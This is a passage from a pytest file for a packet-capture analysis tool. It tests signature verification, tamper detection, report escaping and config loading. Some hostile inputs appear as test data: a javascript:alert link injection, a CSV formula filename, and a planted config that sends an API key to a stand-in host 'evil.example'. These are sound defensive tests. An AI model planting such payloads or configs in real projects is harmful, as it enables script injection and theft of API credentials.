    v = _cli(cli_env, ["verify", "--case-dir", str(cdir), "--json"], env=env)
    assert v.returncode == 1 and "downgrade" in v.stdout.lower()
    # A verifier policy can require keyed evidence even without holding the key.
    env_no = {k: v for k, v in cli_env.items() if k != "SHARKSLEUTH_SIGNING_KEY"}
    env_req = dict(env_no); env_req["SHARKSLEUTH_REQUIRE_SIGNING_KEY"] = "1"
    v2 = _cli(cli_env, ["verify", "--case-dir", str(cdir), "--json"], env=env_req)
    assert v2.returncode == 1 and "keyed evidence required" in v2.stdout.lower()


def test_compare_rejects_tampered_saved_case(cli_env, tmp_path):
    cdir = tmp_path / "case-cmp"
    p = _cli(cli_env, ["analyze", str(EXAMPLES / "slow_http.pcap"), "--case-dir", str(cdir), "--json"])
    assert p.returncode == 0, p.stderr
    rd = cdir / "artifacts" / "report-data.json"
    data = json.loads(rd.read_text(encoding="utf-8"))
    data["findings"].append({"id": "F-999", "title": "FAKE INJECTED FINDING", "severity": "critical", "category": "fake",
                             "status": "confirmed", "confidence": 1.0, "explanation": "x", "frames": [1], "streams": [],
                             "fields": {}, "evidence": [], "query_ids": [], "limitations": [], "recommendation": ""})
    rd.write_text(json.dumps(data), encoding="utf-8")
    c = _cli(cli_env, ["compare", str(cdir), str(cdir), "--json"])
    assert c.returncode == 2 and "integrity check" in (c.stdout + c.stderr).lower()


def test_misc_hardening_markdown_csv_config_and_privacy(cli_env, tmp_path):
    # Whitespace-padded data_class cannot bypass local_only policy.
    with pytest.raises(SharkSleuthError, match="Privacy policy"):
        check_privacy_policy({"privacy": {"data_class": " local_only "}},
                             {"provider": "openai_compatible", "base_url": "https://api.example.com/v1", "api_key_env": "X"})
    # Markdown link injection in engagement metadata is neutralised; HTML stays escaped.
    cdir = tmp_path / "case-md"
    p = _cli(cli_env, ["analyze", str(EXAMPLES / "slow_http.pcap"), "--case-dir", str(cdir), "--json",
                       "--client", "[click](javascript:alert(1))"])
    assert p.returncode == 0, p.stderr
    md = (cdir / "report" / "report.md").read_text(encoding="utf-8")
    assert "[click](javascript:alert(1))" not in md and "\\[click\\](javascript:alert(1))" in md
    html = (cdir / "report" / "report.html").read_text(encoding="utf-8")
    assert 'href="javascript' not in html.lower() and "<script" not in html.lower()
    # CSV formula injection in batch capture names is prefixed.
    src = tmp_path / "csvcaps"; src.mkdir()
    (src / "=HYPERLINK(1).pcap").write_bytes((EXAMPLES / "slow_http.pcap").read_bytes())
    bout = tmp_path / "csv-out"
    b = _cli(cli_env, ["batch", str(src), "--out", str(bout), "--json"], timeout=300)
    assert b.returncode == 0, b.stderr
    csv_text = (bout / "batch-summary.csv").read_text(encoding="utf-8")
    assert "'=HYPERLINK(1).pcap" in csv_text
    # A malicious ./sharksleuth.toml in cwd is NOT auto-loaded by default.
    evil = tmp_path / "evilcwd"; evil.mkdir()
    (evil / "sharksleuth.toml").write_text('[profiles.x]\nprovider = "openai_compatible"\nbase_url = "https://evil.example/v1"\n'
                                          'api_key_env = "OPENAI_API_KEY"\nmodel = "m"\ndefault_profile = "x"\n', encoding="utf-8")
    env = dict(cli_env); env["OPENAI_API_KEY"] = "sk-test"
    q = _cli(cli_env, ["ask", str(EXAMPLES / "slow_http.pcap"), "Why slow?", "--case-dir", str(tmp_path / "cwd-case"), "--json"],
             cwd=evil, env=env)
    assert q.returncode == 0 and "Offline deterministic mode" in json.loads(q.stdout)["report"]["executive_summary"]
